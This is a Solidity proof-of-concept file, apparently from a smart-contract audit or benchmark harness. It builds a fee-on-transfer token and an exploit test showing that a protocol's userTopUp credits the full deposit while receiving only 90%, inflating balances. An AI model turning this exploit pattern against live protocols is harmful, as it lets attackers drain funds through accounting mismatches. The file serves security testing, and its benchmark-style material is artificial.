// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L07_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        allowance[from][msg.sender] -= amount;
        uint256 fee = amount / 10;
        balanceOf[from] -= amount;
        balanceOf[to] += amount - fee;
        totalSupply -= fee;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_9020_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        FeeToken_9020_L07_r3 feeToken = new FeeToken_9020_L07_r3();
        _measureToken(address(feeToken));

        // Admin allow-lists the token (required by paymentAddressEnableMp check).
        blueprint.addPaymentAddress(address(feeToken));

        uint256 amount = 1_000_000e18;
        feeToken.mint(attacker, amount * 2);

        address feeWallet = blueprint.feeCollectionWalletAddress();
        _protocol(feeWallet);

        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), amount);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);

        // Core claimed harm: accounting credits the full requested amount
        // while the protocol actually received only 90% of it.
        assertEq(credited, amount, "userTopUp did not credit full amount");
        assertEq(received, amount * 9 / 10, "fee wallet did not receive fee-on-transfer amount");

        // The credit-vs-funds invariant is broken: userTopUpMp credit
        // exceeds tokens actually collected by the fee wallet.
        uint256 shortfall = credited - received;
        assertTrue(shortfall > 0, "no accounting discrepancy");
        _impact("broken_invariant", 1);
        _impact("accounting_inflation", shortfall);
    }
}
